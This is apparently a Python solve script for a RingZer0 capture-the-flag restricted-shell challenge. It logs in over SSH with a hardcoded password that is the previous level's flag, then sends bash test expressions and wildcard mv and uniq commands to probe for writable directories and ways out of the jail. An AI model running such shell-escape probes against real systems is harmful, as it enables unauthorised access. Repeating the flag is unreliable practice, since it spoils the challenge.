#!/usr/bin/env python3
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until_prompt(chan, seconds=6.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(chunks)
            if "Your input:" in text:
                return text
        time.sleep(0.05)
    return "".join(chunks)


def main():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=20)
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    read_until_prompt(chan)
    tests = [
        "[[ -a ~ ]]",
        "[[ -w ~ ]]",
        "[[ -a ~level1 ]]",
        "[[ -w ~level1 ]]",
        "[[ -a ~level6 ]]",
        "[[ -w ~level6 ]]",
        "[[ -a ~tmp ]]",
        "[[ -w ~tmp ]]",
        "[[ -a ~nobody ]]",
        "[[ -w ~nobody ]]",
        "mv [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] ~level1",
        "uniq [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] ~level1",
        "uniq [a-z][a-z][a-z][a-z].[a-z][a-z][a-z] ~tmp",
    ]
    for line in tests:
        chan.sendall(line + "\n")
        out = read_until_prompt(chan)
        print(f"LINE={line!r} OUT={out.replace(chr(13),'').replace(chr(10),'|')[:260]}", flush=True)
    chan.close()
    client.close()


if __name__ == "__main__":
    main()
